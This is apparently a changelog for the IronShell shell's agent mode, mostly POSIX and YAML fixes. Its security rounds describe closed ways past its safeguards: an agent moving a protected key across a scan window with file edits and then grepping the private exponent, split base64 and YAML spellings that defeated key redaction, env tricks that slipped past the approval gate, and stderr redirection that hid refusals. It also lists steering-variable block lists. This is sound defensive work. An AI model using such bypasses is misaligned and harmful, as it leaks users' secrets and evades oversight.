- **Fixed:** `[[:alpha:]]`, `[[:upper:]]`, `[[:lower:]]`, `[[:alnum:]]`, `[[:print:]]`, `[[:graph:]]`, `[[:punct:]]`, `[[:space:]]`, `[[:blank:]]` and `[[:cntrl:]]` in `ish -b` `sed` and `grep` matched ASCII only (`printf 'caf\303\251' | sed 's/[[:alpha:]]/A/g'` gave `AAAé`, `grep -c '^[[:alpha:]]*$'` gave 0). They now follow glibc's `C.UTF-8` through a table of every code point (`src/posix/ctype.rs`), also in `${x#p}` patterns and globs; a raw invalid byte is in no class, and `grep -i` reads `[:upper:]` and `[:lower:]` as `[:alpha:]` as GNU grep does. A table test compares all ten classes over 2,769 code points with GNU grep.
- **Fixed:** `printf '%d' "'X"` with an invalid first byte gave 1114089 for `\351` (U+110000 plus the byte); it is the byte's value, 233, as in bash. `%f` of a quoted character is its code instead of going to an external `printf`.
- **Fixed:** `$'a\x00b'` and `$'\x00'` kept the NUL; the word ends at it, as in bash. `cut -d $'\n' -f2` printed every line; it reads the input as one record split at newlines.
- **Fixed:** `wc a - < b` (standard input from a regular file, with another operand) padded to 7; it pads to the width of the sizes. `sed -i p d` on a directory is `couldn't edit d: not a regular file` (status 4) and `sed -i p - f` treats `-` as a file name (`can't read -`, status 2). `sort d nofile` names `nofile`, as GNU opens every operand first.

### Security (round 73a)

- **Fixed:** a private JSON Web Key in a file over 4 MiB was read when the object straddled a 64 KiB scan window (2 KiB of overlap), and an agent could move a protected key file's object across a boundary with `file.replace` and `file.append`, then `grep` its private exponent. A file of up to 4 MiB is now judged whole, with no windows. In a larger file each JWK marker (`kty`, `crv`, a `d` member, an escaped letter, their UTF-16 forms) has the JSON object around it, and the YAML or TOML block around it, read from the file and judged on its own, so an object or block of up to 256 KiB is found at any offset; the reading is bounded by 32 times the file's size and fails closed past it. The object around each marker is read on its own in smaller files too, so padding that wore out the whole-buffer object reader before the key hid nothing. The PEM, base64 and escaped-marker rules now scan 256 KiB windows with 32 KiB of overlap, and their reach is bounded (base64 pieces at most 192 separator bytes apart, string literals at most 96 bytes of white space apart are joined), so they too find a key across any boundary. `tests/round73a_security.rs` sweeps the start of a key from 0 to 4,000 bytes before three boundaries, keys of 2 to 16 KiB in JSON, pretty JSON, JSON lines, YAML and TOML with quiet and marker-dense padding, the PEM, escaped, wrapped and split base64 and joined-literal forms, and the agent padding exploit.
- **Fixed:** `tx_rollback()` recovery of a stale transaction wrote, deleted and removed directory trees at the paths its on-disk record named, with no workspace check. Every record is now judged before anything is replayed: the path must be absolute with no `..`, not a network share, resolve inside the workspace (its folder's links and junctions resolved), not be the workspace itself or its `.ironshell` state, and a link at the path is not written through when it leads out; a backup must be a `b<n>` or `d<n>` file in the transaction's own directory. One refused record leaves the whole transaction unreplayed and on disk, and the error names each path.
- **Fixed:** a JWK inside a JSON string nested three levels deep printed; a JSON string that holds a JSON object is now parsed up to four levels deep (was two). YAML text inside a JSON string is still not read as YAML.
- **Fixed:** a YAML JWK whose private member was written as an explicit key (`? d` then `: value`) or with a tag on the key (`!!str d: value`) printed. The line reader and the parsed reading both read these forms now; `open` reads `? key` / `: value` (a scalar key on the `?` line; a collection or a key over lines is refused by name) and drops a tag on a key (`!!str d` is the key `d`).

### Data (round 73a)

- **Fixed:** agent mode hid numbers and settings that describe a secret: `token_ttl: 3600`, `password_min_length: 12`, `secret_rotation_days: 90`, `token_count: 5` (AGENTS.md said a trailing `count` clears the name), `api_key_count`, `otp_digits`, `session_duration`, and the schema columns `primary_key`, `foreign_key`, `sort_key`, `partition_key`, `cache_key`, and `secretary`. Under a secret name whose last word describes a setting, a number, a Bool or a string that does not look like a secret is shown; a secret-looking string is still hidden. `tests/round73a_security.rs` checks over 80 name and value combinations. A unit test in `src/safety.rs` pinned `api_key_count` as hiding its number; it now shows it.
- **Fixed:** `--max-tokens 100` and `--max-tokens=100` in text, and `--token-ttl=3600`, were redacted. A flag whose value is a number under a count or setting name is no secret.
- **Fixed:** under a secret-named YAML mapping, `session:` then `  max_age: 3600` printed `  [REDACTED] [REDACTED]`: the next line's key was taken as the value of `session:`. A key name is never redacted now, and a number under its own non-secret name in such a mapping is shown, as `open` shows it.

### Data analysis (round 73b)

- **Fixed:** `config_edit` wrote a String into a YAML file unquoted when this shell's reader accepted it but other readers did not (`name: @scope/pkg`, a leading `%`, a backtick, a lone `-` or `?`, `=`, `<<`) or read it as another type (`yes`, `on`, a date, `12:30`, `1_000`); it reported `written: true`. A String is now written plain only when `to_yaml` would write it plain and the shell reads it back as that String, and is quoted as `to_yaml` quotes it otherwise (the double-quoted form escapes `U+0085`, `U+2028` and `U+2029`). Checked against PyYAML 6.0.2 on 138 values. `to_yaml` also quotes `=` and `<<` now.
- **Fixed:** an edit whose result does not read back as the old document with only that value changed fails with E_BAD_VALUE and writes nothing (it was E_BAD_STATE).
- **Fixed:** `config_edit` of a TOML or YAML file that starts with a UTF-8 byte-order mark said the key was not in the file; it edits the file and keeps the mark.
- **Added:** `max_by(key)` and `min_by(key)` (the row, not the key), `mode`, `join_rows(left, right, on, {how})` (inner or left join of Arrays of Records on a field or a list of fields), `distinct` (an alias of `unique`), and composite `sort_by` keys: `sort_by(["a", "b desc"])` or `sort_by(fn(r) => [r.a, r.b])`. `pivot`, `histogram`, `unique_by` and `var` are still not builtins; the unknown-name hint points at `sql()`, `group_by` and `variance`.

### POSIX subset (round 73c)

- **Fixed:** `$'\xHH'` and `$'\NNN'` with a value of 0x80 or more gave the Latin-1 character U+00HH, so `$'\xff'` was written as C3 BF and `$'\xc3\xa9'` as four bytes (`Ã©`, `${#x}` 2). They now give the byte: a run that forms UTF-8 is that character (`$'\xc3\xa9'` is `é`, `${#x}` 1), also when the bytes come from separate words or variables (`"$a$b"`), and any other byte is held as itself through `printf`, `echo`, here-strings, `${#x}`, `${x:o:l}`, IFS, `read -d`, `basename`, `dirname`, file names and redirections.
- **Fixed:** a byte that is not UTF-8 held in a variable was lost when the variable was a pattern, delimiter or IFS: `grep -a "$B"` and `grep -F` found nothing, `tr "$B" X` and `sed "s/$B/X/"` changed nothing, `cut -d "$B"` said the delimiter must be a single character, `sort -t "$B"` passed four bytes to Git's sort, `read -d "$B"` ignored the delimiter, and IFS did not split at it. Each now sees the byte. IFS splits as bash 5.2 does: a one-byte character when IFS has that byte, a multibyte character when IFS holds the character (`IFS=é` also splits at a lone `\303`).
- **Fixed:** the internal form of a byte that is not UTF-8 (U+10FF80 to U+10FFFF) collided with real text: valid input holding such a character, and `printf '\364\217\276\200'`, was written back as one byte. A character of that range from outside is now held as its four bytes, and escaped bytes are held the same way, so the encoding is one to one.
- **Fixed:** `printf %c` of a held byte wrote F4 (the first byte of its internal form), `%q` printed the raw byte where bash writes `$'\377'`, and `%-4s` did not pad it (padding counted four bytes); `\uD800` wrote `\u` where bash writes ED A0 80, and `\x` with no hex digit gave no complaint.
- **Fixed:** `sort -n missing f` printed the readable file's lines after the error; GNU sort stops at the first operand it cannot read and writes nothing (status 2), and says `read failed: d: Is a directory` for a directory (ish said `Permission denied` on Windows).
- **Fixed:** `cut`, `head` and `tail` wrote the error for a missing operand before the output of the files named before it, so under `2>&1` the lines were out of order; `head`/`tail` of a directory now print its `==> d <==` header and `error reading 'd': Is a directory`; `uniq d` says `error reading 'd'`.
- **Fixed:** `sed` worded a missing file `sed: x: No such file...` (GNU: `can't read x`), reported it after a `q` that ended the script before the file (`sed q f missing` is silent, status 0, in GNU), and ran on past a directory; it now stops there with `read error on d: Is a directory`, status 4.
- **Fixed:** `tr a b file` ran Git's tr; it is now GNU's `extra operand ‘file’` error in-process, status 1.
- **Fixed:** `wc -L` ran Git's wc, which counts every non-ASCII character as width 0 (`中` was 0, `a中b` 2). It now runs in-process with the column widths of glibc's `wcwidth` (a table of every code point made from glibc 2.41): combining marks and characters that are not printable 0, East Asian wide and fullwidth characters and emoji 2, tabs to the next multiple of 8, and an invalid byte 0. On a corpus of 3,522 code points, 40 mixed strings and 8 invalid byte sequences it matches GNU wc 9.7 on every one.

### Security (round 71a)

- **Fixed:** a private JSON Web Key was printed whole when YAML or TOML quoted its member names (`"kty": RSA` / `"d": ...`, `"kty" = "RSA"` / `"d" = "..."`, `a."kty" = "RSA"` / `a . d = "..."`), when `d:` had its value on the next line, and when the value held a YAML escape (`d: "DVAL\x53ECRET..."`). Rounds 68 to 70 each patched the text reader for the spellings found; now a file or text of up to 4 MiB that holds a JWK member name is parsed with the shell's own JSON, JSON-lines, TOML and YAML readers (all documents) and each mapping is judged by the documented rule, so escapes, quoting, anchors, merge keys and block scalars are resolved as `open` resolves them; a JSON object in a string is parsed in turn (two levels). The walk is bounded (1,000,000 nodes, 64 levels, `--timeout`). The text reader stays as the fallback for text that does not parse and now reads quoted and dotted names, a value on the next line, multi-line scalars and the YAML escapes; output redaction uses both readings.
- **Fixed:** base64 of a key split by a bare backslash (`LS0tLS1CRUdJ\TiBQUklW\...`) was printed: the backslash was read as the start of an escape and took the next character with it. The scan now also reads the text with every byte that is not a letter or digit as a one-byte separator, which loses nothing of base64 of a PEM block, so a backslash and every other ASCII punctuation character (also `+`, `/`, `-`, `_` and `=`) split the key in vain; a table test covers the 32 characters and the escape forms at piece sizes 1 to 16, 20, 56, 60, 64 and 76, on read and in output.
- **Fixed:** YAML text redaction hid only the first scalar under a secret name: the continuation lines of a plain or quoted scalar, the later elements of `password: [a, b]`, and a nested mapping under `password:` printed raw. The whole value node is now redacted, keeping keys, dashes and the line count. `tests/round69a_security.rs` pinned `password:` then `- name: web` as unchanged; the item's value is now redacted, as `open` redacts it.
- **Fixed:** `open()` of YAML printed the value of `other: *p` for `password: &p V`. A value anchored under a secret name is handed to the output redactor when an alias or merge key copies it, and is `[REDACTED]` wherever it lands.
- **Changed:** `nice`, `nohup`, `setsid`, `stdbuf`, `timeout`, `xargs`, `sudo`, `doas`, `time`, `command`, `exec`, `ionice`, `chrt`, `taskset` and `unbuffer` around `env` (or `env` around them) no longer hide a steering assignment from the rule: `nice env PATH=/x prog` is exit 77 as `env PATH=/x prog` is, and so is `sudo PATH=/x prog`. `HF_*`, `HUGGINGFACE_*` and `TRANSFORMERS_*` are steering names.
- **Fixed:** `grep("a\\", f)` returned `[]`; a pattern that ends in a lone backslash is now E_BAD_ARG `Trailing backslash`, as GNU grep says.

### Release engineering (round 71b)

- **Fixed:** `--explain -b` did not look inside command substitutions, so `V=$(git describe)` was predicted `allow` (the run needs approval) and `x=$(cat ../secret.txt)` was `allow` (the run refuses it). The commands inside `$(...)`, backticks and `$(< file)` are now judged wherever the substitution stands: assignments, arguments, redirection words, here-strings, `for` lists, conditions, `$((...))` and `${x:-...}` operands.
- **Fixed:** `--explain -b` said `allow` for an in-process utility that declines its arguments and runs as a program through the gate (`find -delete`, `find -exec`, `sed 'w f'`, `sed 'r f'`, `sort -o`, `sort --files0-from`, `cat -A`, `tr -c`, plain `date`); these are now `exec`, `approve`. `mktemp` with an absolute template, `-p DIR` or `../` is judged by the write jail (`deny` outside the workspace). A differential test compares the prediction with the agent-mode run for over 100 scripts.
- **Changed:** a transaction still open at the end of an `ish -c` or script run (an uncaught error, or no `tx_commit()`) is rolled back, with a note on stderr; before, the edits stayed and `.ironshell/tx` was orphaned. A transaction left by a killed or crashed process is listed in `tx_status().stale`, and `tx_rollback()` in the next process rolls it back; each transaction now keeps `owner.json` and `undo.jsonl` beside its backups.
- **Changed:** an exec approval binds a file that an approved program wrote earlier in the same run, and that is unchanged since, by its path (`written-by-this-run`) instead of its content hash, so a build-then-checksum release script (`tar -cf out/src.tar src; sha256sum out/src.tar`) can be approved once.
- **Fixed:** a line ending in a bare builtin name (`z = x | flatten`) took a `(` at the start of the next line as its argument list; that line is now a statement of its own.
- **Added:** `project_version()` reads pyproject.toml (`[project].version`, `[tool.poetry].version`) and Chart.yaml (`version`), and `project_version({all: true})` lists every version found with its file and key (Chart.yaml's `appVersion` included).
- **Added:** `config_edit(path, key, value, {dry_run})` changes one value of a TOML, YAML or JSON file in place, keeping comments, order, quoting and line ends, and checks the result by parsing it; values it cannot edit safely (anchors, aliases, block scalars, multi-line strings, arrays, values shared through a merge) are refused. (`config_set` was already the name of the shell-settings builtin.)
- **Changed:** `tar_create` stores a link with mode 0777, as GNU tar does (it was 0644), and the note for a skipped link says its target is outside the archived folder or cannot be read (a link made by WSL is unreadable from Windows).

### POSIX subset (round 71c)

- **Fixed:** `sort -n` read only text that was a whole number, so `2.0.0-rc1` and `10.1.1` sorted as 0 and `printf '%s\n' 1.4.2 1.10.0 0.9.9 2.0.0-rc1 10.1.1 | sort -n | tail -n1` printed `2.0.0-rc1`, where GNU sort prints `10.1.1`. It now reads the longest numeric prefix as GNU sort does (blanks, an optional `-`, digits, one decimal point; no `+`, no thousands separator), compares it exactly (20-digit numbers too), and breaks ties by the bytes of the line unless `-s` is given. `-g`, `-h` and `-V`, and keys with those options (`-k2,2g`), run in-process with GNU's order (`strtold` prefixes with `inf`, `nan` and `0x`; units `K` to `Q` with one decimal point; gnulib's `filevercmp`), where they ran a `sort` program found on PATH. A generated corpus of 1,782 lines (versions, negatives, a leading `+`, blanks, empty lines, `1e3`, `0x10`, `inf`/`nan`, `1,234`) sorts byte for byte as GNU sort 9.7 does under 51 option sets.
- **Fixed:** the in-process tools turned bytes that are not UTF-8 into U+FFFD. `cat`, `head -c`, `tail`, `sort`, `uniq`, `cut`, `sed`, `tee`, `tr`, `grep`, `printf %s`, `echo`, `read`, `$( )`, `$(< f)` and here-strings now pass such bytes through unchanged; a 256-byte-values file goes through 108 forms byte for byte as bash and GNU coreutils do (52 before). `tr` works on bytes in every locale, and the last mapping of a repeated byte wins (`tr aa xy` maps `a` to `y`). `wc -m` counts the characters only, and `wc -w` splits at the Unicode spaces as well as `\v` and `\f`. `grep` leaves out a line (or an `-o` match) that is not UTF-8 and writes `grep: NAME: binary file matches` to standard error after that file's output, and reads a file with a NUL byte as binary: no line is printed, a NUL ends a line for `-c`, and `-a` (`--text`) prints the lines. `$( )` drops NUL bytes with bash's `warning: command substitution: ignored null byte in input`, and `read` drops them.
- **Fixed (security):** in agent mode a refusal by the approval gate or a steering rule was written where the command's standard error went, so `{ env printf hi; } 2>/dev/null`, a loop or `if` with `2> f`, a `$( )` and a pipeline stage under `2>&1` hid the refusal and its token from the agent, or wrote it into `f`. The refusal now goes to the real standard error with its token in every such context; a file a `2>` names around a group, loop or `if` is created and left empty.
- **Fixed:** the in-process `grep` printed the error for a missing operand before the matches of the operands named before it, so under `2>&1` the lines were out of order; it now reports in operand order. `grep -c`, `-L` and `-Hc` of a directory print the line GNU grep prints for it (`0`, the name, `d:0`) after `grep: d: Is a directory`, status 2.
- **Fixed:** a `for` loop over a literal list whose body ran only builtins let the later stages open their `>` files before its globs ran, so `for f in a b; do echo *; done | cat > o` listed `o`; bash does not (36 of 40 runs). A command substitution anywhere in a command's words now runs before the command's globs, as in bash, so `printf '%s\n' * $(pwd) | wc -l > o` counts `o` (4; bash 39 of 40). A `tee` stage creates its file only once a program has started, not at a substitution of builtins: `{ echo $(echo *); } | tee o >/dev/null` does not list `o` (bash 29 of 30).
- **Fixed:** the SIGPIPE status under `set -o pipefail` in four shapes where bash gives 141 in 25 to 30 of 30 runs and ish gave 0: `tail -n +N` before the reader now passes its input on as it reads (`for i in $(seq 1 4000); do echo xxxxxxx; done | tail -n +2 | head -n1`); a builtin whose words hold a `$( )` starts after the substitution and `printf` writes line by line (`printf '%s\n' $(cat f) | head -n2` of 400 lines); an `awk` that exits at line N (`NR==N{exit}`, `NR>=N`, `NR>N`, `{...; exit}`) has read the 4 KiB blocks up to that line (`seq 1 40000 | awk 'NR==2{exit}'`; 10,000 lines stay 0, as in bash); and `sort` sorts and writes after its input has all come (`grep x f | sort | grep -m1 x` of 128 KiB). The 4,017 firm points of round 69's sweep give the same 3,998 matches as before, and round 70's timing sets now match bash's majority at 822 of 833 firm T2 points (770 before) and 588 of 590 T4 points (555 before).
### Security (round 69a)

- **Fixed:** a private JSON Web Key written as YAML with plain values (`kty: EC`, `crv: P-256`, `x: abc`, `y: def`, `d: ...`) was printed whole by `cat`, `ish -b cat`, `head` and `grep`; only the quoted form was refused. An object whose `kty` is `RSA`, `EC`, `OKP` or `oct` is now judged as a JWK however its values are written. The line reader also reads a list of keys under `keys:`, a flow mapping, a block scalar (`d: |`), a value after an anchor or tag (`d: &x ...`), an alias to a scalar (`d: *x`), a merge key (`<<: *a`, `<<: [*a, *b]`) of a block or flow mapping, 4-space indentation, TOML dotted keys (`key.d = "..."`) and a TOML multi-line string. The file is refused and the private values are redacted in output.
- **Fixed:** running a private key as a script printed its body: under `--agent`, `bash FILE`, `sh FILE`, `ish -b FILE`, `ish FILE` (any extension), `ish --explain FILE` and an `import` of the file made each line a command or a parse error that quoted it. The script file is now judged by the content rule `cat` applies and refused with E_POLICY_DENY (exit 77) before any of it is parsed; on Windows the parent shell refuses `bash FILE`, `sh FILE` and a shebang script before it starts the child.
- **Fixed:** base64 of a key split by a separator outside round 68's list (`|`, an em, ideographic or narrow no-break space, a soft hyphen, a direction mark, form feed, vertical tab, NUL, `<br>`, `&#32;`, `&nbsp;`, `\x20`, ` `, a backslash and newline, `%09`, `%0A`, `/*c*/`, a YAML sequence of pieces) was returned by `cat` and `open` and printed by `print` and `printf`. A separator is now any byte outside the base64 alphabet, any byte of a character that is not ASCII, and an escape or a piece of markup that spells one with letters (a backslash escape, an HTML entity, a tag, percent-encoding, a `/* */` comment, the `- ` of a YAML item); the decode still reads at most 512 characters from a marker, and redaction joins pieces across at most 256 bytes of separators.
- **Fixed:** a YAML parse error quoted the value of its line, so `open("e1.yaml")` with `password: "UNCLOSED...` printed the password. In agent mode, when the line holds a secret or a value under a secret name, the quoted parts of the message and the value are `[REDACTED]`.
- **Fixed:** an anchor before a plain value (`password: &p VALUE`, also with a tag) and a sequence under a secret name (`password:` or `password: &p`, then `- VALUE` lines) were printed raw in text. Both are redacted; a list item that is a mapping is left to the other rules.
- **Fixed:** `env -S 'HOME=/zz env'`, `env --split-string=...`, `env -iS ...`, and a nested `env env PGHOST=x prog` reached the approval gate, so an approval passed a variable that is E_POLICY_DENY when written plainly. The words of a `-S` string and of each nested `env` are now judged by `env_set_refusal`, before any approval.
- **Changed:** an agent cannot set `ASAN_OPTIONS`, `MSAN_OPTIONS`, `UBSAN_OPTIONS`, `LSAN_OPTIONS`, `TSAN_OPTIONS`, `HF_HOME` or `MAILPATH`, and a `TZ` value that starts with `.` (`TZ=./x`) is a path value.
- Checked and unchanged: a refused `unset HOME` already leaves `$?` at 77 (the report's exit status 0 was the script's last command); approval tokens for `> f`, `>> f`, `2> f` and `&> f` already differ, and one does not approve another. Both are pinned by `tests/round69a_security.rs`.
### Operations (round 69b)

- **Fixed:** the regex builtins compiled their pattern on every call. `regex_match`, `regex_find`, `regex_find_all`, `regex_split`, `regex_replace`, `grep()`, `sed_replace` and `sd_replace` now keep up to 128 compiled patterns per thread (least recently used first out; patterns over 4 KiB are not kept). 20,000 `regex_replace` calls in a `map` took 11.9 s of CPU in a debug build and take 0.44 s; the same loop with `replace` takes about 0.25 s.
- **Fixed:** `len`, `sum`, `avg`, `product`, `keys` and `values` called with an argument (`len(rows)`) copied the whole value before reading it, and a call stage of a pipeline (`rows | count_by(.path)`) copied its piped input once more than it used. The ops tester's 150,000-line aggregate script went from 15.5 s to 9.9 s of CPU (debug build); values read from a variable are still copied, which is most of what remains.
- **Fixed:** `--explain -b` called `set` and `command -v` `exec`/`approve` and `test`/`[` `unknown`, though the run does all of them in-process with no approval (`test` judges the file after a file test by the read jail, `test -d /` is `deny`, as the run refuses it); it judges every shell builtin and in-process utility as the run does now. A command with a prefix assignment (`X=1 ls`) was explained as the in-process utility while the run uses the program, which needs approval in agent mode; it is `exec`/`approve` now. `mkdir x`, `touch x` and `tee x` were listed twice.
- **Fixed:** in agent mode `zcat` and `gunzip` (shell scripts on PATH in Git for Windows) failed with E_OUTSIDE_WORKSPACE naming the script's path and offered no token. A script found on PATH outside the workspace runs with the real `sh` through the approval gate, as `gzip -dc` does: E_NEEDS_APPROVAL with a token, and it runs once approved.
- **Added:** YAML double- and single-quoted scalars may run over several lines, folded as YAML 1.2 and PyYAML fold them (a line break is a space, each empty line a line break, white space around a break dropped, a `\` at the end of a line in double quotes joins the lines with nothing between). 140 cases match PyYAML 6.0.2 (`tests/round69b_yaml_cases.json`). One that is never closed is an error that names its key (`the double-quoted scalar of `m` is not closed before the end of the document`) instead of quoting its text, and a quoted scalar with text after its closing quote says so. A quoted mapping key that runs over several lines is an error, as in PyYAML. The escapes `\ `, `\<TAB>`, `\N`, `\_`, `\L` and `\P` are read.
- **Changed:** in agent mode a bare String over 64 KiB (32 times the handle threshold) prints as an `@handle` summary with `@bytes`, `@lines`, its first 5 lines and a hint to narrow it with `handle(id) | lines | where(...)`; it printed whole (a 3.4 MB `cat` of a log was 3.4 MB of output). Arrays and Records keep the 2048-byte threshold; a String's is higher because a file an agent reads to edit it should arrive whole. `--deterministic`, `ish -b` and `IRONSHELL_HANDLE_BYTES=0` are unaffected.
- **Added:** `date_parse` reads a stamp with no year in the current year, in UTC: the syslog `Nov 30 13:55:36` without a format, and any text with a format that names no year (`date_parse("Nov 20 10:00:06", "%b %d %H:%M:%S")`, which was an error).
- **Deferred:** INI, systemd-unit and dotenv readers (M5) are not added this round.
### POSIX subset (round 69c)

- The status 141 that a writer gets under `set -o pipefail` when its reader stops early is decided by a timing model of bash instead of round 68c's size limits per tool. The limits gave 141 where bash gives 0: `for i in $(seq 1 3); do echo x$i; done | sed 1q`, `seq 1 3000 | sort -rn | sed 1q`, `seq 1 12000 | sed 1q`, and `seq 1 20000 | grep -q 1` inside `if` took the wrong branch. A writer now dies when it had more than a pipe holds (64 KiB) left beyond the reader's first read, or when it wrote after the reader exited; the time of that is measured on a clock that advances by the cost bash pays for each command (fork, program start, builtin, command substitution, block writes at each tool's speed). The constants were fitted to about 4,000 points, producers x readers x sizes from 1 KiB to 1 MiB with 30 bash 5.2 runs each; of the 4,017 points where bash gives one answer in at least 24 of 30 runs, ish gives it at 3,998 (round 68c's limits: 2,943), and where bash varies it gives the majority's answer at 173 of 237 points (round 68c: 136). A reader of any form that left output unread (`sed -n '1p;1q'`, a `while read` loop that breaks) is judged the same way, and a tool that passes on its input writes a short output in one write at the end, so `seq 1 100000 | cut -c1-2 | uniq | head -3` is 0 as in bash. The status of a `for` loop still depends on how its list is written when the reader is `head`, because bash's does (`for i in $(seq 1 64); ...| head -n1` is 141 in 29 of 30 runs, `L=$(seq 1 64); for i in $L; ...` is 0 in 30 of 30).
- A producer that runs programs, substitutes commands or writes files is stopped at its first write after the reader has exited on the same clock, rather than at its first write after the reader had its lines; the stops round 68c pinned (`while true; do touch f$i; ...; done | head -2` leaves 3 files) are unchanged, and `while true; do echo x > f$i; ...; done | head -1` leaves 33 files where it left 2 (bash: about 45).
- A `$(...)` in the first stage of a pipeline after a glob no longer makes the later stages open their `>` files before the glob: `{ echo *; echo $(echo z); } | cat > o` writes `a b` without `o`, as bash does in 30 of 30 runs. The files open when the substitution runs, so `{ x=$(echo q); echo *; } | cat > o` still lists `o`.
- A program outside the subset that feeds a stopping reader gets 141 by the same rule, also under `--timeout` and for `sed`, `grep` and `read` readers: `tac f | head -n1` of a 280 KB file was 0 under `--timeout`. A program that a `head` reader stops is read for up to a pipe's worth or half a second more, so a program with a short output finishes and keeps its status (`tac` of a 4 KB file is 0); before, a program still running when `head` had its line was killed and given 141 however little it had left. On Windows a program's speed is not that of the GNU tool on Linux, so near the 64 KiB edge a program that writes as it goes (`awk`, `nl`) can still differ from bash.

### Agent docs and YAML (round 68b)

- **Fixed:** the first example in AGENTS.md, `code = file.read("main.rs")`, failed with E_BAD_STATE because `code` is a module name. It reads `src = ...` now. AGENTS.md lists all 108 module names that cannot be variable names (it listed 6 and "..."), the README and llms-full.txt examples that assigned to `net`, `agent` and `monitor` use other names, and llms-full.txt section 5.11 lists all 108 modules (it listed 38). `tests/round68b_agent.rs` checks both lists against the modules the shell binds and fails when an `ish` example in a context file assigns to a module name. The refusal is E_BAD_STATE with "is the name of a built-in module and cannot be used as a variable name"; AGENTS.md now says so.
- **Added:** `from_yaml`, `from_yaml_all` and `open` read YAML block scalars: literal `|` and folded `>`, the chomping indicators `-` and `+`, an explicit indentation digit, a comment after the header, as a mapping value or a sequence item (a GitHub workflow's `run: |`). They read anchors and aliases (`&a`, `*a`) on a value, a sequence item or inside a flow collection, and merge keys (`<<: *a`, `<<: [*a, *b]`, `<<: {k: v}`): a key the mapping writes wins over a merged one, and the earlier mapping of a merge list wins. The aliases of one document expand to at most 1,000,000 nodes; past that the call is E_BUDGET_EXCEEDED (a billion-laughs document stops in about a second), also under `open`. On 183 documents (block scalars with every chomping and indentation form in mapping and sequence context, a GitHub Actions workflow, docker-compose and GitLab files with anchors and `<<`, a multi-document Kubernetes manifest, error cases) compared with PyYAML 6: 0 equal before and 165 after; 0 differed silently after; 14 are errors in both; the 4 left are a tag (`!!str 5`), an anchor on a key (`&a k: v`), a repeated anchor name (PyYAML refuses it, the YAML specification allows it, IronShell lets the later one win) and a workflow whose `on:` key PyYAML reads as the boolean `true` (YAML 1.1).
- **Changed:** what the YAML reader still refuses is named: explicit tags (`!!str`, `!Ref`), an anchor or alias on a mapping key, a block scalar inside a flow collection, a malformed block header (`|x`), an alias with no anchor, and a merge key whose value is not a mapping or a list of mappings. The hint no longer says "convert it to JSON and use from_json", which no builtin could do. AGENTS.md states what is read and what is refused.
### POSIX subset (round 68c)

- Under `set -o pipefail`, a stage that a reader cut off (`head`, `sed q`, `grep -m`, `grep -q`, a group of `read`s) has status 141, as in bash, for `seq`, `cat`, `sort`, `tr` and the other in-process tools as well as for loops: `seq 1 100000 | head -1`, `cat big | sed 1q` and `sort big | head -1` were 0, so `set -e`, `if`, `!` and `||` took the wrong branch. Bash decides it by a race, so the rule is by size, from the majority of 30 runs per case: a stage dies when the reader left more than 64 KiB plus its first read unread for `cat` (`head` reads 8 KiB, `sed` 4 KiB, `grep` 64 KiB, `read` and `head -c` none), 48 KiB for `seq`, 10 KiB for `sort`, 36 KiB for any other in-process tool, 300 lines for a `while` loop, group or `if`, and 20 lines for a `for` loop. A filter whose own reader died (`tr` in `seq | tr | head -1`) counts all its output as unread. A stage that wrote less than that finishes first and keeps its own status.
- `IFS=: read a b c` on `a:b:c:` gives `c`, not `c:`, and a CSV line with a trailing comma (`IFS=, read a b c` on `1,2,3,`) no longer keeps it in the last field. As bash does, a single non-whitespace separator that closes the last field is dropped; a rest with two (`c::`, `c:d:`) or with another field before it (`c d:` under `IFS=': '`) is kept whole.
- A producer stops at its reader through any chain of `tr`, `cut`, `sed s///`, `grep` and `uniq` stages and plain `cat`, and when the reader is a `{ read; }` group, a `while read ...; do ...; break; done` loop or a command with `2>/dev/null` (the endless `while true; do echo y; done | tr y z | head -2` hung until `--timeout`). `sort` cannot be passed through, as in bash, where `... | sort | head -1` waits for the end of its input.
- A producer that runs a program, substitutes a command or writes a file now stops at its first write after the reader has what it takes, as bash's dies of SIGPIPE: `while true; do touch f$i; echo $i; i=$((i+1)); done | head -2` leaves 3 files (it ran to the `--timeout` or the journal limit and left thousands). A producer that only computes and prints is still stopped once it wrote more than a pipe holds. Through a filter such as `tr` the producer stops after the filter's second 4096-byte block, as bash's does.
- A later stage's `>` file is opened after a `{ }`, `if` or `while` first stage has expanded its words, when that stage only runs bash builtins before the expansion: `{ echo *; } | cat > o` no longer lists `o` (bash: 5 of 40 runs). A first stage that runs a program, or a `$(...)`, before the glob still sees the file, as in bash (`{ touch z; echo *; }`: 37 of 40).
- A redirected loop or group writes its standard error to the file as each command ends, as it does standard output: `for i in 1 2; do echo $i >&2; cat a; done 2> a` shows the first line to the `cat` in the second round.
- Errors bash and GNU report, which `ish -b` ran silently: `shift 1 2` (`shift: too many arguments`, ends the script with status 1), `sed '2,3q'` (`command only uses one address`), `sed 's/o/0/gg'`, `s///pp` and `s///2p3` (`multiple g options to s command` and the like), `cut -f-` (`invalid range with no endpoint: -`) and `printf 'a%'` (`missing format character`, after the text before it), all with status 1.
- An integer constant in `$(( ))` too large for 64 bits wraps, as bash's does (`$(( 999999999999999999999 ))` is `3875820019684212735`); it stopped with `value too great for base`.
- `grep -q` leaves the input after its first match unread, as `-m1` does, so `head`-like and `read` readers after it agree with bash.
### Security (round 68a)

- Base64 of a private key that was split by separators (spaces, tabs, commas, quotes, `" + "`, a JSON array of pieces, a line break inside the first 14 characters, dots, `%20`, no-break and zero-width spaces) is refused on read and redacted whole in output. The scan drops the separators before it looks for the marker and still decodes at most 512 characters.
- A JSON Web Key is judged object by object, replacing the "any `kty` in the text" test: private when an object has `kty` and a `d`/`p`/`q`/`dp`/`dq`/`qi` (`k` for `oct`) that is a base64url string of 8 or more characters, or has `d` with `n` and `e`, `crv`, or `x` and `y` and no `kty`. It covers JWK sets, a JWK inside a JSON string (one or two levels of escaping), YAML and TOML mappings, and member names written with `\u0064`, for `cat` and `open`. A file with a `kty` and unrelated `d`/`p`/`q`/`k` fields elsewhere, or a public JWK set, is no longer refused. Files up to 4 MiB are read whole for this, larger files in their 64 KiB windows.
- `search_code` and any `file.ext:N:text` line keep their line number and first word when the file is named `auth.py`, `token.txt` or `password.md`.
- `ish -b` `export`, `X=v cmd` prefixes and inherited variables apply the rule `set_env` applies (one function): `export TZ=/x` and `export TERM=a/b` are refused. The steering list gains `PGHOST`, `PGSERVICEFILE`, `PG*` connection and SSL variables, `MYSQL_*`, `SQLITE_*`, `VAULT_*`, `CONSUL_*`, `REDISCLI_*`, `FPATH`, `SVN_SSH` and `CVS_RSH`, for `set_env` too.
